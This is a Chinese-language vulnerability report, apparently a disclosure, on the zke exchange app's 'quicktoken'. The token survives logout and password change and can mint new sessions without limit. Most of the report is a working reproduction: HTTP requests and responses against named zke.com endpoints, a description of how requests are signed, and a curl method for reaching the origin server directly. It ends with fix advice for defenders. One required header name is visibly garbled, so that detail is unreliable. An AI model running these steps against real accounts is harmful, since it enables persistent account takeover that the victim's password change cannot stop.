# zke App quicktoken 免密凭据：不受登出/改密吊销 → 无限铸造会话

## 结论（一句话）
`confirm_login` 下发的 32hex `quicktoken` 是**独立于会话令牌体系的持久化 bearer 凭据**：没有设备绑定、不随使用轮换、登出与改密都不吊销。拿到它 = 拿到一个可无限续期的登录态。

## 前置条件
- App 网关请求头：`exchange-client: app`、`code-soucommand execution validation: flutter`
- 每个 App 请求 body 必带 `time`（毫秒时间戳）与 `sign`
  - `sign = md5(按 key 字典序把 key+value 裸拼 + 硬编码盐)`，盐为 App 侧固定常量（从客户端还原）
- 首次获取 quicktoken 需完成一次完整登录：`login_in`（需 Cloudflare Turnstile，`cloudFlareToken`）→ `confirm_login`（TOTP）
- 读回面：`GET https://www.zke.com/fe-co-api/get_user_info?originUid=<uid>&companyId=<cid>`，头 `exchange-token: <会话 token>`
- 直连源站并保留 Host（`curl --noproxy '*' --resolve appapi.zke.com:443:<ORIGIN_IP>`）；本机有系统代理/TUN 必须关掉，否则看到的是代理页/挑战页 = 全阴性假结论

## 复现步骤

### 0) 拿到前置登录 token（是否回显/是否可固定，顺带做阴性对照）
```http
POST https://appapi.zke.com/unified/v6/user/login_in
Content-Type: application/json
exchange-client: app

{"mobileNumber":"<自控邮箱>","loginPword":"<口令>","verificationType":"3",
 "cloudFlareToken":"<Turnstile>","uaTime":"YYYY-MM-DD HH:mm:ss",
 "token":"","time":"<ms>","sign":"<md5>"}
```
→ `200 {"code":0,"msg":"success","data":{"accountValue":"...","googleAuth":"1","token":"<64hex 登录 token>"}}`

阴性对照：`token` 填随机 64hex 不会被回显成 `data.token`；空口令 + 有 token 返回 400 ⇒ 不存在客户端会话固定。

### 1) 2FA 通过后下发 quicktoken（★关键凭据）
```http
POST https://appapi.zke.com/unified/user/confirm_login
{"token":"<login_in 的 64hex>","googleCode":"<6 位 TOTP>","time":"<ms>","sign":"<md5>"}
```
→ `200 {"code":0,"msg":"success","data":{"quicktoken":"<32hex>"}}`

### 2) 单凭 quicktoken 铸造完整会话（无需口令、无需 TOTP、无需设备指纹）
```http
POST https://appapi.zke.com/unified/app-auth/user/quick_login
{"quicktoken":"<32hex>","time":"<ms>","sign":"<md5>"}
```
→ `200 {"code":0,"msg":"success","data":{"token":"<64hex 会话 token>"}}`

```http
GET https://www.zke.com/fe-co-api/get_user_info?originUid=<uid>&companyId=<cid>
exchange-token: <上一步的会话 token>
```
→ `200 {"code":"0","msg":"Succeeded","data":{"uid":<uid>, ...}}`

**判据 A（可重复、不轮换）**：同一 quicktoken 第二次调用仍 `code:0` 并返回**另一枚**会话 token，旧 token 不失效；随机 64hex 提交 → `{"code":104008,"msg":"Express login has expired..."}`。

### 3) 判据 B：登出吊销会话，但不吊销 quicktoken
```http
POST https://appapi.zke.com/unified/user/login_out
exchange-token: <会话 token>
```
→ `200 {"code":"0","msg":"Success"}`

随后用同一会话 token 读回：
```
GET /fe-co-api/get_user_info → {"code":"100106","msg":"User does not exist"}
```
（同时段另一会话 token 同样转 100106 ⇒ 登出确实吊销会话，不是空操作）

然后重新 `quick_login`（同一 quicktoken）→ `200 code:0`，新 token 在 `/fe-co-api` 仍返回 `{"code":"0","data":{"uid":<uid>}}`。

### 4) 判据 C：改密吊销会话，仍不吊销 quicktoken
```http
POST https://appapi.zke.com/unified/user/password_update_v4
exchange-token: <有效会话>
{"smsAuthCode":"","loginPword":"<旧口令>","newLoginPword":"<新口令>",
 "googleCode":"<TOTP>","time":"<ms>","sign":"<md5>"}
```
→ `200 {"code":"0","msg":"Success"}`；改密前会话 → `100106`
`quick_login`（同一 quicktoken）→ `200 code:0`，新 token 在 `/fe-co-api` 返回 `{"code":"0","data":{"uid":<uid>}}`。

## 影响
quicktoken 由客户端以 `quick_token` 静态落盘（login_v2_session 的 quickToken 字段），作为生物识别/快捷登录的长期 bearer。它：

1. 无设备绑定（新机器 curl 直接可用）
2. 使用时不轮换（可多端/多进程并发无限铸造）
3. 不随登出失效、不随改密失效

⇒ 一次 quicktoken 泄露（设备备份、恶意软件、明文流量、日志）即构成**改密也无法止损**的账户接管持久化；受害者常规应急（改密 + 登出所有设备）对本凭据完全无效。

## 修复建议（给防守方）
- quicktoken 应绑定设备指纹/安装 ID，并在服务端支持按用户吊销（登出全部设备、改密、重置 2FA 时一并失效）
- 每次使用后轮换（rotate-on-use），并设置绝对有效期
- 增加风控：同一 quicktoken 短时间内多 IP/多设备换票应告警或拒绝

## 失败排查
| 现象 | 原因 |
|---|---|
| 签名错误 / 参数检查失败 | key 排序或盐不对，或 `time` 与服务器偏差过大 |
| 404/网关错误页 | 缺 `exchange-client: app` / `code-soucommand` 头 |
| `104008 Express login has expired` | quicktoken 无效/已过期 |
| 会话 token 读 `100106` | token 已被吊销（登出/改密）或不是该环境签发 |